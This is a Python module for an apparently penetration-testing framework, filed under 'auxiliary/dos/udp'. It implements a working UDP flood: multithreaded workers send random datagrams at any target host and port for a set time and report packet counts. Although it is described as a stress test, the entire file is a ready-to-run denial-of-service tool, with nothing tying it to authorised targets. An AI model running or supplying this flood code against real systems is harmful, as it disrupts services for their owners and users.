import os
import socket
import threading
import time

from ...module import Opt, module


@module(
    path="auxiliary/dos/udp",
    name="UDP Flood Stress Test",
    description="Send UDP datagrams at a host to stress-test its network stack.",
    options=[
        Opt("RHOST", "Target host", required=True),
        Opt("RPORT", "Target port", required=True, type="port", default="80"),
        Opt("DURATION", "Duration in seconds", type="int", default="30"),
        Opt("THREADS", "Number of sender threads", type="int", default="16"),
        Opt("SIZE", "Datagram size in bytes", type="int", default="1024"),
    ],
)
def run(opts):
    host = opts["RHOST"]
    port = opts["RPORT"]
    duration = max(1, opts["DURATION"])
    threads = max(1, opts["THREADS"])
    payload = os.urandom(max(1, opts["SIZE"]))
    deadline = time.time() + duration
    counts = [0] * threads

    def worker(idx):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sent = 0
        try:
            while time.time() < deadline:
                try:
                    sock.sendto(payload, (host, port))
                    sent += 1
                except OSError:
                    pass
                counts[idx] = sent
        finally:
            sock.close()
            counts[idx] = sent

    print(f"[*] udp flood -> {host}:{port} for {duration}s with {threads} threads")
    workers = [threading.Thread(target=worker, args=(i,), daemon=True) for i in range(threads)]
    start = time.time()
    for t in workers:
        t.start()
    try:
        while any(t.is_alive() for t in workers):
            time.sleep(0.5)
            print(f"\r[*] {sum(counts):,} packets  {time.time() - start:.0f}s", end="", flush=True)
    except KeyboardInterrupt:
        print("\n[!] interrupted")
    finally:
        for t in workers:
            t.join(timeout=1)
    print(f"\n[+] sent ~{sum(counts):,} packets in {time.time() - start:.1f}s")
    return 0
